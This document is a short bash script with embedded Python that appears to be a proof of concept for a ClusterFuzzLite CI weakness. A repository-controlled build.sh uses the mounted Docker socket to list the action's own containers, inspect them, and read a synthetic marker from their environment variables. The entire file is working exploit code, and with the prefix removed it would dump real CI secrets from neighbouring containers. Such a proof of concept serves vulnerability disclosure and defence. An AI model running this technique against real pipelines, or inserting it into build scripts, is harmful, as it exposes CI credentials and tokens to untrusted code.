#!/bin/bash
set -eu

python3 - <<'PY'
import http.client
import json
import socket
import urllib.parse

SOCKET = "/var/run/docker.sock"
MARKER_PREFIX = "CFL_SECURITY_MARKER="

def request(path):
    sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    sock.connect(SOCKET)

    sock.sendall(
        f"GET {path} HTTP/1.1\r\n"
        "Host: localhost\r\n"
        "Connection: close\r\n\r\n".encode()
    )

    response = http.client.HTTPResponse(sock)
    response.begin()
    body = response.read()
    status = response.status
    sock.close()

    if status != 200:
        raise SystemExit(f"[POC] Docker API returned HTTP {status}")

    return json.loads(body)

print("[POC] repository-controlled build.sh executed")

filters = {
    "ancestor": [
        "gcr.io/oss-fuzz-base/clusterfuzzlite-build-fuzzers:v1",
        "gcr.io/oss-fuzz-base/clusterfuzzlite-build-fuzzers:ubuntu-24-04-v1"
    ]
}

encoded = urllib.parse.quote(
    json.dumps(filters, separators=(",", ":")),
    safe=""
)

containers = request("/containers/json?filters=" + encoded)

print("[POC] Matching CFL action containers:", len(containers))

for container in containers:
    obj = request("/containers/" + container["Id"] + "/json")

    for item in obj.get("Config", {}).get("Env", []):
        if item.startswith(MARKER_PREFIX):
            print("[POC] SYNTHETIC MARKER:", item.split("=", 1)[1])
            raise SystemExit(0)

raise SystemExit("[POC] synthetic marker not found")
PY
